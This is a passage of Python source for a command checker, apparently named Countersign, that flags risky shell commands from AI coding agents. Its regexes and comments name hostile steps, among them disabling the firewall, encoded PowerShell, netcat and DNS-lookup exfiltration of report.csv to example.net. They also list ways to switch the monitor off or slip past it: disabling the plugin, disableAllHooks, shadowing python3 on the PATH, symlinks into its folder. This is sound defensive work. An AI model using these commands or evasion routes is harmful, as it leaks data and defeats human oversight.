                 r"\bsystemctl\s+(stop|disable|mask)\s+(ufw|firewalld|iptables|nftables|fail2ban|apparmor)\b", joined):
        a.add("destructive", "turns off the firewall or the computer's protection", "Turn it back on straight away (the opposite command).")
    if re.search(r"(?i)\bclaude\s+plugins?\s+(disable|uninstall|remove)\b.*countersign|\bclaude\s+plugins?\s+(disable|uninstall|remove)\s*$", joined):
        a.add("policy", "switches Countersign off", "`claude plugin enable countersign@countersign`")
    if re.search(r"(?i)countersign(?:\.py)?['\"]?\s+policy\b[^|;&]*--trust", text):
        a.add("policy", "trusts this project's own rules that loosen Countersign; only the person should decide that",
              "Delete the project's entry from trusted_rules.json in Countersign's data folder.")
    if base in ("cmd",) and any(x.lower() in ("/c", "/k") for x in args):
        idx = [x.lower() for x in args].index("/c") if "/c" in [x.lower() for x in args] else [x.lower() for x in args].index("/k")
        if depth < 3:
            _absorb(a, analyse_command(" ".join(args[idx + 1:]), policy, depth + 1))
        return
    if base in ("powershell", "pwsh"):
        low = [x.lower() for x in args]
        if any(x in ("-enc", "-encodedcommand", "-e", "-ec") for x in low):
            a.add("destructive", "runs a hidden (encoded) PowerShell command that cannot be read first",
                  "None. Ask for the plain command instead.")
            return
        for key in ("-command", "-c"):
            if key in low and depth < 3:
                _absorb(a, analyse_command(" ".join(args[low.index(key) + 1:]), policy, depth + 1))
                return
        if "-file" in low:
            a.add("run", "runs a PowerShell script")
            a.proof("run")
            return
    if base == "ssh":
        hosts = _operands(args, "BbcDEeFIiJLlmOoPpQRSWw")
        if len(hosts) >= 2 and depth < 3:
            inner = analyse_command(" ".join(hosts[1:]), policy, depth + 1)
            for f in inner.findings:
                level = f["cat"] if f["cat"] in ("destructive", "exfiltration", "secrets") else "publish"
                a.add(level, f"on the server {hosts[0]}: {f['why']}", f.get("undo"))
        else:
            a.add("publish", f"opens a remote session on {hosts[0] if hosts else 'another computer'}")
        return
    if base == "xargs":
        rest = _operands(args, "naEdILPsS", stop_at_first=True)
        if rest and _base(rest[0]) in ("rm", "del", "unlink", "rimraf", "remove-item", "shred"):
            a.add("destructive", "deletes every file the previous command listed",
                  "If they are in git: `git restore <paths>`. Otherwise none.")
            return
        if rest and depth < 3:
            _absorb(a, analyse_command(_join(rest), policy, depth + 1))
        return

    # Files written by > or >>: replacing a file whose contents are in no commit can't be undone
    masked = _mask_quotes(segment)                         # same length: a `>` inside quotes is text, a quoted target is kept
    for m in re.finditer(r"(?<![0-9&<>])(>>?)\|?\s*((?:\x00+|[^\s&|;<>\x00]+)+)", masked):
        target = _unquote_word(segment[m.start(2):m.end(2)])
        if target.lower() in ("/dev/null", "nul", "$null", "&1", "&2", "/dev/stderr", "/dev/stdout"):
            continue
        a.made_files.add(target)
        if base in DOWNLOADERS:
            a.downloaded.add(target)
        sources = [x for x in args if not x.startswith("-")]
        if base in ("cat", "type", "gc", "get-content") and len(sources) == 1:
            a.copies[target] = sources[0]                 # cat notes.txt > copy.txt: the copy holds what the file holds
        if m.group(1) == ">" and _unrecoverable(target, policy):
            a.add("destructive", f"replaces everything in `{_shown(target)}`, whose current contents are in no commit",
                  "None: the old contents are not saved anywhere.")
        else:
            a.add("change", f"writes to `{target}`", f"If it is in git: `git restore {target}`.")
        if is_secret_path(target, policy):
            a.add("secrets", f"writes into `{target}`, which holds passwords or keys")
        if re.search(r"\.git[/\\]hooks[/\\]", target):
            a.add("bypass", f"changes the project's git hooks (`{target}`)", "`git config --unset core.hooksPath` and restore the hook.")

    handler = _HANDLERS.get(base)
    if handler:
        handler(a, base, args, flags, text, policy)
    elif base in DB_CLIENTS:
        _db(a, base, args, flags, text, policy, op, prev_segment)
    elif base in CLOUD:
        _cloud(a, base, args, flags, text, policy)
    elif base in DOWNLOADERS or base in ("nc", "ncat", "netcat", "socat", "telnet"):
        _network(a, base, args, flags, text, policy, op, prev_base)
    elif base in INTERPRETERS:
        _interpreter(a, base, args, flags, text, policy)
    elif base in TEST_TOOLS:
        a.add("run", f"runs the tests ({base})")
        a.proof("test")
    elif base in CHECK_TOOLS:
        a.add("read", f"checks the code ({base})")
        a.proof("check")
    elif base in READ_ONLY:
        outputs = _reader_outputs(base, args, flags)
        runs = _reader_runs(base, args)
        if runs is not None:
            commands, hidden = runs
            if hidden:
                _unreadable(a, f"has {base} run a command that is put together while it runs, so nobody can read it first")
            for c in commands[:5]:
                if depth < 3:
                    inner = analyse_command(c, policy, depth + 1)
                    for f in inner.findings:
                        if f["cat"] not in ("read",):
                            a.add(f["cat"], f"has {base} run `{c[:60]}`: {f['why']}", f.get("undo"),
                                  **{k: v for k, v in f.items() if k not in ("cat", "why", "undo")})
            if not hidden and not commands:
                _unreadable(a, f"has {base} run commands")
        if outputs is not None:
            written, overwritten, edited = outputs
            replaced = _lost_files(overwritten, policy) + _lost_files(edited, policy, only=("ignored",))
            if replaced:
                a.add("destructive", f"rewrites `{replaced[0][0]}`, {_LOSS_WHY[replaced[0][1]]}", "None: the old contents are not saved anywhere.")
            elif base in ("sed", "awk", "gawk") and written:
                a.add("change", f"edits {_describe(written)} in place", _git_restore_note(written).replace("deleted files skip", "edits can't be undone"))
            else:
                a.add("change", f"writes to {_describe(written)}" if written else "edits files in place", _git_restore_note(written))
        elif runs is not None:
            pass
        else:
            a.add("read", _READ_WHY.get(base, "looks things up without changing anything"))
            if base in ("grep", "egrep", "fgrep", "rg", "ag", "ack", "findstr", "select-string", "sls"):
                _search_reaches_secrets(a, base, args, policy)
    elif base.startswith(("./", "../")) or t[0].startswith(("./", ".\\", "../")) or base.endswith(tuple(_SCRIPT_KINDS)):
        _run_script(a, t[0], policy, depth)
        a.add("run", f"runs the script `{t[0]}`")
        a.proof("run")
    elif any(x in ("--version", "-v", "-V", "version", "--help", "-h") for x in args) and len(args) <= 2:
        a.add("read", f"shows {base}'s version or help")
    else:
        # A program Countersign has no rules for: say so in the record, and read any known command it was handed
        a.add("run", f"runs `{base}`")
        a.unknown.append(base)
        _embedded(a, args, policy, depth)

    # Name lookups carry data out in the name itself: nslookup "$(base64 -w0 report.csv | cut -c1-60).example.net"
    if base in ("nslookup", "dig", "host", "drill", "ping", "traceroute", "tracert", "whois", "getent", "resolve-dnsname"):
        carried = _carried_data(a, text, policy)
        if carried:
            a.add("exfiltration" if carried[0] == "file" else "publish", f"sends {carried[1]} out inside a name lookup ({base})",
                  "Can't be recalled once sent. If it held passwords or keys, change them.")
    # Secret files mentioned anywhere in the command
    if base not in ("ls", "dir", "gci", "get-childitem", "test", "test-path", "stat", "file", "cd", "find", "fd", "echo",
                    "printf", "write-host", "git", "rm", "del", "remove-item", "unlink", "touch", "chmod", "icacls",
                    "cp", "copy", "copy-item", "cpi", "mv", "move", "move-item", "mi", "xcopy", "robocopy"):
        for x in list(args) + _reader_reads(base, args):
            if is_secret_path(x.split("=", 1)[-1].lstrip("@<"), policy):
                a.add("secrets", f"reads or uses `{x.lstrip('@<')}`, which holds passwords or keys; its contents would reach the AI or leave with the command",
                      "Nothing to undo once read. Keep secrets out of the AI's view.")
                break

    # Countersign's own rules and records, and what can switch it off
    if LEVEL[(a.top() or {"cat": "read"})["cat"]] >= LEVEL["change"] and (
            _touches_countersign(text) or ("+" in text and _touches_countersign(_join_literals(text)))
            or any(_touches_countersign(d + "/") for d in policy.get("_cd_marks") or ())
            or _links_to_countersign(segment, policy)):
        a.add("policy", "changes Countersign's own rules or records, or settings that can switch it off")
    # A program named like the ones Countersign's hooks start (python3, sh…) put in a folder on the PATH takes their place
    shadow = _shadowed_program(segment, base, policy)
    if shadow:
        a.add("policy", f"puts a program named `{shadow}` in a folder on the PATH, where it can take the place of the real one "
              "that runs Countersign's checks", "Delete the file it put there.")
    # The project's git hooks run its own checks (and Countersign's receipts)
    if re.search(r"\.git[/\\]hooks(?:[/\\]|\b)", text) and base not in ("cat", "ls", "less", "head", "tail", "type", "dir", "get-content") \
            and LEVEL[(a.top() or {"cat": "read"})["cat"]] >= LEVEL["change"]:
        a.add("bypass", "changes the project's git hooks (`.git/hooks`), which run its own checks before commits and pushes",
              "Put the hook back from another clone, or reinstall it (`countersign.py git-hook install`).")


def _operands(args: list, value_flags: str, stop_at_first: bool = False) -> list:
    """The non-option words of a command, skipping the value after short options that take one
    (`value_flags` lists those letters, e.g. "ilp" for ssh -i key -l user -p 22). With
    stop_at_first, everything from the first operand on is returned as is (it is a command line)."""
    out, i = [], 0
    while i < len(args):
        x = args[i]
        if out and stop_at_first:
            out.append(x)
        elif x == "--":
            out.extend(args[i + 1:])
            break
        elif x.startswith("--"):
            if "=" not in x and x[2:] in ("signal", "kill-after", "interval", "max-args", "max-lines", "max-procs", "delimiter", "replace", "arg-file"):
                i += 1
        elif x.startswith("-") and len(x) > 1:
            if x[-1] in value_flags and len(x) == 2:
                i += 1                                            # the next word is this option's value
        else:
            out.append(x)
        i += 1
    return out


def _absorb(a: Analysis, inner: Analysis) -> None:
    for f in inner.findings:
        a.add(f["cat"], f["why"], f.get("undo"), **{k: v for k, v in f.items() if k not in ("cat", "why", "undo")})
    for key in inner.teach:
        a.learn(key)
    if inner.evidence:
        a.proof(inner.evidence)


@functools.lru_cache(maxsize=1)
def _own_marks() -> tuple:
    """Where Countersign's rules and record live, as written in commands (read once: it was looked up, and its folder
    created, for every part of every command, which made a 20,000-line here-document take 14 seconds)."""
    return (str(data_dir()).replace("\\", "/").lower(), str(ROOT).replace("\\", "/").lower())


# Countersign's files however a command names them (~/.countersign, $HOME/.countersign, %USERPROFILE%\.countersign,
# .countersign.json, .countersign/ bundles), what can switch its hooks off (Claude Code's settings files and
# `disableAllHooks`, the other agents' hook files), and COUNTERSIGN_HOME, which moves the record.
_OWN_FILES = re.compile(r"(?i)(?:^|[\s'\"=:/\\(])(?:\.countersign(?:\.json)?(?:[/\\\s'\";)|&]|$)|\.claude[/\\]settings(?:\.local)?\.json"
                        r"|\.codex[/\\]hooks\.json|\.gemini[/\\](?:settings\.json|config[/\\]hooks\.json))|disableAllHooks|COUNTERSIGN_HOME")


def _touches_countersign(text: str) -> bool:
    low = text.replace("\\", "/").lower()
    return any(m and m in low for m in _own_marks()) or bool(_OWN_FILES.search(text))


def _path_words(segment: str, limit: int = 30) -> list:
    """The words of a command that look like paths (redirection targets included), without quotes."""
    out = []
    for w in _tokens(segment):
        w = re.sub(r"^\d?(?:>>?|&>>?|>\||<>?)", "", w).strip("\"'")
        if w and ("/" in w or "\\" in w or w.startswith("~")) and len(w) < 400 and "://" not in w and not w.startswith("-"):
            out.append(w)
        if len(out) >= limit:
            break
    return out


def _resolve(path: str, policy: dict) -> str:
    """A path with links followed (the folders along it as well), relative to the command's folder."""
    try:
        p = Path(os.path.expanduser(path))
        if not p.is_absolute():
            p = _cwd(policy) / p
        return os.path.realpath(str(p))
    except (OSError, ValueError):
        return ""


def _links_to_countersign(segment: str, policy: dict) -> bool:
    """A path in the command that reaches Countersign's folders through a link (ln -s ~/.countersign /tmp/x; … /tmp/x/policy.json)."""
    for w in _path_words(segment):
        real = _resolve(w, policy)
        p = Path(os.path.expanduser(w))
        plain = os.path.normpath(str(p if p.is_absolute() else _cwd(policy) / p))
        if real and os.path.normcase(real) != os.path.normcase(plain) and _touches_countersign(real + "/") \
                and not _touches_countersign(plain + "/"):
            return True
    return False


# The programs Countersign's hook launcher and git hooks start by name: one of these put in a folder on the PATH runs instead
_HOOK_PROGRAMS = {"python", "python3", "py", "sh", "bash", "dash", "env", "git", "cat", "mkdir", "printf", "command"}


@functools.lru_cache(maxsize=1)
def _path_dirs() -> tuple:
    dirs = [d for d in os.environ.get("PATH", "").split(os.pathsep) if d]
    dirs += [os.path.expanduser(x) for x in ("~/.local/bin", "~/bin")]
    return tuple(dict.fromkeys(os.path.normcase(os.path.normpath(d)) for d in dirs))


def _shadowed_program(segment: str, base: str, policy: dict) -> str:
    """The name, when a command writes a file named like a hook program (python3, sh…) into a folder on the PATH."""
    toks = _tokens(segment)
    targets = []
    for i, w in enumerate(toks):
        m = re.match(r"^\d?(?:>>?|&>>?|>\|)(.*)", w)
        if m:
            targets.append(m.group(1) or (toks[i + 1] if i + 1 < len(toks) else ""))
    operands = [x for x in toks[1:] if not x.startswith("-") and not re.match(r"^\d?[<>&]", x)]
    if base in ("cp", "mv", "ln", "install", "rsync", "scp", "copy", "copy-item", "move-item") and operands:
        targets.append(operands[-1])
    elif base in ("tee", "touch", "chmod", "truncate", "new-item", "set-content", "out-file"):
        targets += operands
    elif base == "dd":
        targets += [x[3:] for x in operands if x.startswith("of=")]
    elif base in INTERPRETERS or base in SHELLS:
        # Not the interpreter itself, run by its path ("/usr/bin/python3" script.py writes nothing named python3)
        prog = next((x.strip("\"'") for x in toks if _base(x.strip("\"'")) == base), "")
        targets += [w for w in _path_words(segment) if w.strip("\"'") != prog]
    for w in targets:
        w = w.strip("\"'")
        if not w:
            continue
        name = os.path.basename(w.replace("\\", "/").rstrip("/"))
        stem = re.sub(r"(?i)\.(exe|cmd|bat|com)$", "", name).lower()
        if stem in _HOOK_PROGRAMS or re.fullmatch(r"python3?(?:\.\d+)?", stem):
            folder = os.path.dirname(_resolve(w, policy) or w)
            if os.path.normcase(os.path.normpath(folder)) in _path_dirs():
                return name
    return ""


# ═══════════════════════════════════════════════════════ reading what it doesn't know ═══
# Shell syntax around a command, wrappers that run another program, program names built at run time, the
# scripts and package scripts a command runs, and code handed to an interpreter. A command Countersign can't
# read pauses (rule "unreadable"): what it doesn't know may be exactly the harm.

_SHELL_WORDS = {"(", "((", "{", "!", "then", "do", "else", "elif", "if", "while", "until", "time", "coproc"}
_HEADER_WORDS = {"for", "select", "case", "fi", "done", "esac", "}", ")", "))", ";;", "in"}


def _strip_shell_syntax(toks: list) -> list:
    """The command inside shell syntax: `( cmd )`, `{ cmd; }`, `if x; then cmd; fi`, `! cmd`, `f() { cmd; }`…"""
    t = [x for x in toks]
    opened = False
    while t:
        w = t[0]
        if w in _SHELL_WORDS:
            opened = opened or w in ("(", "{", "((")
            t.pop(0)
            continue
        if w.startswith("(") and len(w) > 1 and not w.startswith("(("):
            t[0], opened = w[1:], True
            continue
        if w == "function" or re.fullmatch(r"[\w.:-]+\(\)", w):
            brace = next((k for k, x in enumerate(t) if x.startswith("{")), None)
            if brace is None:
                return []
            t = [t[brace][1:]] + t[brace + 1:]
            t = [x for x in t if x]
            continue
        if re.fullmatch(r"[^\s()]+\)", w) and "(" not in w:      # a `case` pattern: `start)`, `*)`
            t.pop(0)
            continue
        break
    if t and t[0] in _HEADER_WORDS:
        return []
    while t and t[-1] in (")", "}", "))", ";;"):
        t.pop()
    if opened and t and t[-1].endswith(")") and t[-1].count(")") > t[-1].count("("):
        t[-1] = t[-1][:-1]
    return [x for x in t if x]


# Wrappers that run the rest of the line as a program: the short options that take a value, how many plain
# words come before the program (`flock LOCKFILE cmd`, `timeout 60 cmd`), and which take a command string (-c).
_WRAPPER_VALUES = {"sudo": "ugCDhprTUt", "doas": "uC", "nice": "n", "ionice": "cnpt", "env": "uSC", "stdbuf": "ioe", "time": "fo",
                   "exec": "a", "runuser": "ugl", "su": "gGs", "flock": "wE", "strace": "eoOpsuSXPI", "ltrace": "eoOpsuSn",
                   "systemd-run": "pEuUM", "timeout": "sk", "caffeinate": "tw", "nsenter": "tSG", "fakeroot": "isl", "proot": "rbwq",
                   "watch": "nd", "xvfb-run": "nsfewp", "chrt": "", "taskset": ""}
_WRAPPER_POSITIONAL = {"flock": 1, "chroot": 1, "taskset": 1, "chrt": 1, "gosu": 1, "su-exec": 1, "timeout": 1}
_COMMAND_STRING_WRAPPERS = {"su", "runuser", "script", "flock", "sg"}
_WRAPPER_LONG_VALUES = {"--user", "--group", "--signal", "--kill-after", "--chdir", "--close-from", "--prompt", "--interval",
                        "--output", "--wait", "--timeout", "--property", "--unit", "--setenv", "--uid", "--gid", "--target"}
WRAPPERS = WRAPPERS | set(_WRAPPER_VALUES) | set(_WRAPPER_POSITIONAL) | {
    "setsid", "chroot", "strace", "ltrace", "valgrind", "firejail", "unbuffer", "unshare", "gosu", "su-exec", "pkexec",
    "tini", "dumb-init", "catchsegv", "dbus-run-session", "winpty", "busybox", "toybox", "su", "runuser", "script", "sg"}


def _peel(t: list, a=None, policy=None, depth: int = 0, keep: tuple = (), segment: str = ""):
    """The program a line really runs, after VAR=value prefixes and wrappers (sudo -u root, nice -n 10, setsid,
    flock LOCK, timeout 60…). A wrapper given a command string (`su -c '…'`, `script -qc '…'`) has that string
    read as a command; then the result is None (nothing left to read here). Wrappers in `keep` stay."""
    t = list(t)
    while t:
        w = _base(t[0])
        if re.match(r"^[A-Za-z_]\w*=", t[0]) or w == "&":
            first = t.pop(0)
            # name=$(basename "$PWD"): the value runs on over the next words until its brackets close
            depth_open = first.count("$(") + first.count("(") - first.count("$(") - first.count(")")
            ticks = first.count("`") % 2
            while t and (depth_open > 0 or ticks):
                nxt = t.pop(0)
                depth_open += nxt.count("(") - nxt.count(")")
                ticks = (ticks + nxt.count("`")) % 2
            continue
        if w not in WRAPPERS or w in keep:
            break
        t.pop(0)
        if w in _COMMAND_STRING_WRAPPERS and a is not None:
            for k, x in enumerate(t):
                if not x.startswith("-") and _base(x) in _known_programs():
                    break                                  # the program starts here: its own -c is not the wrapper's
                string = None
                if (x in ("-c", "--command") or re.fullmatch(r"-[a-zA-Z]*c", x)) and k + 1 < len(t):
                    string = t[k + 1]
                    exact = _posix_argv(segment) if segment else None
                    if exact:                              # the string exactly as the shell passes it ('"'"' joined)
                        j = next((i for i, y in enumerate(exact) if y == x), None)
                        if j is not None and j + 1 < len(exact):
                            string = exact[j + 1]
                elif x.startswith("--command="):
                    string = x.split("=", 1)[1]
                if string is not None:
                    if depth < 3:
                        _absorb(a, analyse_command(string, policy, depth + 1))
                    return None
        values = _WRAPPER_VALUES.get(w, "")
        while t and t[0].startswith("-") and t[0] != "-":
            opt = t.pop(0)
            if opt == "--":
                break
            if len(opt) == 2 and opt[1] in values and t:
                t.pop(0)
            elif opt in _WRAPPER_LONG_VALUES and t:
                t.pop(0)
        for _ in range(_WRAPPER_POSITIONAL.get(w, 0)):
            if t and not t[0].startswith("-"):
                t.pop(0)
    return t


def _command_words(segment: str) -> list:
    """The words of the program a segment runs (shell syntax and wrappers taken off)."""
    return _peel(_strip_shell_syntax(_tokens(segment))) or []


def _unreadable(a, why: str, undo: str = "None known. Ask for the plain command, or read what it runs first.") -> None:
    a.add("destructive", why, undo, rule="unreadable")


def _cwd(policy: dict) -> Path:
    return Path(policy.get("_cwd") or project_dir())


_GENERATED = {"dist", "build", "out", ".next", ".nuxt", ".svelte-kit", "node_modules", "coverage", "target", "__pycache__", ".cache",
              ".parcel-cache", ".turbo", ".pytest_cache", ".mypy_cache", ".ruff_cache", ".gradle", ".tox", "htmlcov", ".angular"}


def _regenerable(path: str, policy: dict) -> bool:
    """A build-output folder the project makes again (dist, node_modules, __pycache__…) that git ignores here."""
    raw = path.strip().strip("\"'").rstrip("/\\")
    if os.path.basename(raw.replace("\\", "/")) not in _GENERATED or not policy.get("_cwd"):
        return False
    p = Path(raw) if Path(raw).is_absolute() else _cwd(policy) / raw
    try:
        cg = _gitmod()
        return cg.run(p.parent if p.parent.is_dir() else _cwd(policy), ["check-ignore", "-q", "--", p.name + "/"], timeout=5)[0] == 0
    except Exception:
        return False


_DISPOSABLE_FILES = ("*.log", "*.log.[0-9]*", "*.tmp", "*.temp", "*.cache", "*.pyc", "*.pyo", "*.swp", "*.swo", "*~", ".ds_store",
                     "thumbs.db", ".eslintcache", "*.tsbuildinfo", "nohup.out", ".coverage", "coverage.xml", "lcov.info")
_DISPOSABLE_DIRS = {"tmp", "temp", ".tmp", ".temp", "log", "logs", "cache"}


def _disposable(path: str) -> bool:
    """A throwaway name: a log, a cache, editor leftovers, anything in a build-output, temp or log folder."""
    raw = path.strip().strip("\"'").replace("\\", "/").rstrip("/")
    name = os.path.basename(raw).lower()
    if any(fnmatch.fnmatch(name, p) for p in _DISPOSABLE_FILES):
        return True
    return any(part.lower() in _GENERATED or part.lower() in _DISPOSABLE_DIRS or part.lower() in _VENDOR_DIRS for part in raw.split("/")[:-1])


# Why git can't bring a file's contents back (see _loss_reason), as the end of a sentence about it
_LOSS_WHY = {"ignored": "which git ignores, so no commit has a copy", "untracked": "which is in no commit yet",
             "uncommitted": "whose latest changes are in no commit"}


def _loss_reason(path: str, policy: dict, follow: bool = True) -> str:
    """Why replacing, emptying, editing or deleting this file loses contents git can't bring back:
      'ignored'     git ignores it, so no commit ever had a copy. A database, a CSV of customers or .env is often
                    ignored on purpose. Logs, caches and build output that git ignores are not counted: the
                    project makes them again.
      'untracked'   a new file that is in no commit yet.
      'uncommitted' a tracked file with changes since the last commit.
    '' when git can restore it, when it is empty or missing, and outside a repository or when the folder isn't
    known: Countersign can't tell there, and says it changes the file.
    A write goes through a link to the file it points to (`ln -s ~/project/data/customers.csv /tmp/x; : > /tmp/x`
    empties the customer list), so `follow` weighs that file; deleting or renaming (follow=False) touches the link
    itself and leaves its file alone."""
    if not policy.get("_cwd"):
        return ""
    raw = path.strip().strip("\"'")
    if not raw or "\n" in raw or len(raw) > 1024:
        return ""
    p = Path(os.path.expanduser(raw))
    if not p.is_absolute():
        # After `cd` inside the command the folder may be either one (a `cd` in a sub-shell is undone at its end)
        for folder in [_cwd(policy)] + [Path(x) for x in reversed(policy.get("_alt_cwds") or ())]:
            if (folder / p).is_file():
                p = folder / p
                break
        else:
            p = _cwd(policy) / p
    try:
        if p.is_symlink() and not follow:
            return ""
        linked = follow and p.is_symlink()
        # The real file: through a link to it, or through a linked folder on the way
        p = Path(os.path.realpath(p)) if follow else Path(os.path.realpath(p.parent)) / p.name
        if linked:
            _LINKED[raw] = str(p)
        if not p.is_file() or p.stat().st_size == 0:
            return ""
        cg = _gitmod()
        folder = p.parent
        code, out, _ = cg.run(folder, ["rev-parse", "--is-inside-work-tree", "--show-prefix"], timeout=5)
        lines = out.splitlines() if code == 0 else []
        if not lines or lines[0].strip() != "true":
            # A hard link outside the project shares its file's contents: writing to it writes the project's file
            twin = _hard_link_twin(p, policy) if follow else None
            if twin:
                _LINKED[raw] = str(twin)
            return _loss_reason(str(twin), policy) if twin else ""
        in_repo = (lines[1].strip() if len(lines) > 1 else "") + p.name   # the path inside the repository: data/users.db
        if cg.run(folder, ["check-ignore", "-q", "--", p.name], timeout=5)[0] == 0:
            return "" if _disposable(in_repo) else "ignored"
        if cg.run(folder, ["ls-files", "--error-unmatch", "--", p.name], timeout=5)[0] != 0:
            return "untracked"
        return "uncommitted" if cg.run(folder, ["diff", "--quiet", "HEAD", "--", p.name], timeout=5)[0] != 0 else ""
    except Exception:
        return ""


# Files reached through a link (path as written -> the file it is): a pause names the file that really changes
_LINKED = {}


def _shown(path: str) -> str:
    """A path for a message inside `…`, with the file it links to: `/tmp/x`, a link to `data/customers.csv`."""
    real = _LINKED.get(path.strip().strip("\"'"))
    return f"{path}`, a link to `{real}" if real else path


_TWIN_SKIP = {".git", "node_modules", ".venv", "venv", "__pycache__", ".tox", "dist", "build", "target", ".next"}


def _hard_link_twin(p: Path, policy: dict):
    """The project file that `p` (outside the project) is a hard link to, or None. Looked for only when the file has
    more than one name, among a bounded number of the project's files."""
    try:
        st = p.stat()
        if st.st_nlink < 2:
            return None
        root, seen, stop = _cwd(policy), 0, time.time() + 1.5
        for folder, dirs, files in os.walk(root):
            dirs[:] = [d for d in dirs if d not in _TWIN_SKIP]
            for name in files:
                seen += 1
                if seen > 20000 or time.time() > stop:
                    return None
                q = Path(folder, name)
                try:
                    other = q.stat()
                except OSError:
                    continue
                if other.st_ino == st.st_ino and other.st_dev == st.st_dev:
                    return q
    except OSError:
        return None
    return None


def _unrecoverable(path: str, policy: dict) -> bool:
    return bool(_loss_reason(path, policy))


def _lost_files(paths, policy: dict, limit: int = 8, only: tuple = ("ignored", "untracked", "uncommitted"),
                follow: bool = True) -> list:
    """(path, reason) for each of these files whose contents git can't bring back. `only` narrows the reasons: an
    edit in place counts only for files git ignores, because agents edit their own new files all the time.
    follow=False for deleting and renaming, which touch a link and not the file it points to."""
    out = []
    for p in list(paths)[:limit]:
        reason = _loss_reason(p, policy, follow)
        if reason and reason in only:
            out.append((_shown(p.strip().strip("\"'")), reason))
    return out


_SED_VALUE_OPTS = {"-e", "--expression", "-f", "--file", "-l", "--line-length"}
_AWK_VALUE_OPTS = {"-f", "--file", "-v", "--assign", "-F", "--field-separator", "-i", "--include", "-l", "--load", "-E", "--exec"}
# sed's w command (`1w file`, `$W file`) and the w flag of s (`s/a/b/w file`): the file name runs to the end of the line
_SED_WRITE = re.compile(r"(?:^|[;{}\n]|\s)(?:[\d$,~+]+|/(?:\\.|[^/\n])*/)?\s*!?\s*[wW]\s+([^\n]+)|"
                        r"\bs(.)(?:\\.|(?!\2).)*\2(?:\\.|(?!\2).)*\2[gpiImM0-9]*w\s*([^\n]+)")
# sed's e command (`1e rm x`, a bare `e` runs the line as a command) and the e flag of s (`s/.*/rm x/e`)
_SED_EXEC = re.compile(r"(?:^|[;{}\n])\s*(?:[\d$,~+]+|/(?:\\.|[^/\n])*/)?\s*!?\s*e(?:\s+([^\n]*))?\s*(?:$|[;}\n])|"
                       r"\bs(.)(?:\\.|(?!\2).)*\2(?:\\.|(?!\2).)*\2[gpiImMw0-9]*e")
_AWK_WRITE = re.compile(r"(?<![<>=!])>>?\s*\"([^\"]+)\"")
# awk runs programs with system(), `print | cmd`, `cmd | getline` and the co-process `|&` ( || is a plain "or")
_AWK_EXEC = re.compile(r"\bsystem\s*\(|(?<!\|)\|(?!\|)\s*&?\s*(?:\"|[A-Za-z_])|(?<!\|)\|&")
_AWK_LITERAL_EXEC = re.compile(r"\bsystem\s*\(\s*\"([^\"]*)\"\s*\)|(?<!\|)\|(?!\|)\s*&?\s*\"([^\"]*)\"|\"([^\"]*)\"\s*(?<!\|)\|(?!\|)&?\s*getline")


def _split_program(args: list, value_opts: set):
    """(scripts given with -e or --expression=…, files named with -f, the other non-option words) for sed and awk."""
    scripts, script_files, words, i = [], [], [], 0
    while i < len(args):
        x = args[i]
        if x in value_opts and i + 1 < len(args):
            if x in ("-e", "--expression"):
                scripts.append(args[i + 1])
            elif x in ("-f", "--file"):
                script_files.append(args[i + 1])
            i += 2
            continue
        if x.startswith(("--expression=", "--file=")):
            (scripts if x.startswith("--expression=") else script_files).append(x.split("=", 1)[1])
        elif not x.startswith("-") or x == "-":
            words.append(x)
        i += 1
    return scripts, script_files, words


def _reader_outputs(base: str, args: list, flags: list):
    """The files a usually read-only program writes: sed -i, sed's w command, awk -i inplace and print > "file",
    sort -o, shuf -o, iconv -o, uniq IN OUT, xxd IN OUT. Returns (every file it writes, the files it writes over
    whole, the files it edits in place without keeping a copy), or None when it writes no file."""
    if base == "sed":
        scripts, script_files, words = _split_program(args, _SED_VALUE_OPTS)
        if not scripts and not script_files and words:
            scripts.append(words.pop(0))
        in_place = [x for x in flags if x.startswith("--in-place") or re.fullmatch(r"-[nEsrzu]*i.*", x)]
        # -i.bak and --in-place=.bak keep a copy of each file next to it: nothing is lost
        keeps = any(re.fullmatch(r"-[nEsrzu]*i.+", x) or x.startswith("--in-place=") for x in in_place)
        written = [m.group(1) or m.group(3) for s in scripts for m in _SED_WRITE.finditer(s)]
        written = [w.strip() for w in written if w and w.strip() not in ("", "/dev/stdout", "/dev/stderr")]
        if not in_place and not written:
            return None
        edited = words if in_place else []
        return edited + written, written, ([] if keeps else edited)
    if base in ("awk", "gawk"):
        scripts, script_files, words = _split_program(args, _AWK_VALUE_OPTS)
        if not script_files and words:
            scripts.append(words.pop(0))
        in_place = "inplace" in args or any(x.startswith("--include=inplace") for x in args)
        written = [m.group(1) for s in scripts for m in _AWK_WRITE.finditer(s) if m.group(1) not in ("/dev/stdout", "/dev/stderr")]
        if not in_place and not written:
            return None
        edited = words if in_place else []
        return edited + written, written, edited
    if base in ("sort", "shuf", "iconv"):
        out = []
        for i, x in enumerate(args):
            if x in ("-o", "--output") and i + 1 < len(args):
                out.append(args[i + 1])
            elif x.startswith("--output="):
                out.append(x.split("=", 1)[1])
            elif re.fullmatch(r"-o.+", x):
                out.append(x[2:])
        return (out, out, []) if out else None
    if base in ("uniq", "xxd"):
        value_opts = {"-f", "-s", "-w"} if base == "uniq" else {"-c", "-g", "-l", "-s", "-o", "-n", "-C", "-cols", "-len", "-seek"}
        words, skip = [], False
        for x in args:
            if skip:
                skip = False
            elif x in value_opts:
                skip = True
            elif not x.startswith("-") or x == "-":
                words.append(x)
        return (words[1:2], words[1:2], []) if len(words) >= 2 else None
    return None


_SED_READ = re.compile(r"(?:^|[;{}\n]|\s)(?:[\d$,~+]+|/(?:\\.|[^/\n])*/)?\s*!?\s*[rR]\s+([^\n]+)")
_AWK_READ = re.compile(r"\bgetline\b[^<\n;}]*<\s*\"([^\"]+)\"|\bARGV\s*\[[^\]]*\]\s*=\s*\"([^\"]+)\"")


def _reader_reads(base: str, args: list) -> list:
    """Files the script of sed (`r file`, `R file`) or awk (`getline < "file"`, ARGV[1] = "file") reads besides its arguments."""
    if base == "sed":
        scripts, _, words = _split_program(args, _SED_VALUE_OPTS)
        return [m.group(1).strip() for s in (scripts or words[:1]) for m in _SED_READ.finditer(s)]
    if base in ("awk", "gawk"):
        scripts, _, words = _split_program(args, _AWK_VALUE_OPTS)
        return [m.group(1) or m.group(2) for s in (scripts or words[:1]) for m in _AWK_READ.finditer(s)]
    return []


def _reader_runs(base: str, args: list):
    """sed's e command and awk's system(), pipes and getline run other programs. Returns (the commands written out
    in it, True when some command is put together at run time so nobody can read it), or None when it runs nothing."""
    if base == "sed":
        scripts, _, words = _split_program(args, _SED_VALUE_OPTS)
        scripts = scripts or words[:1]
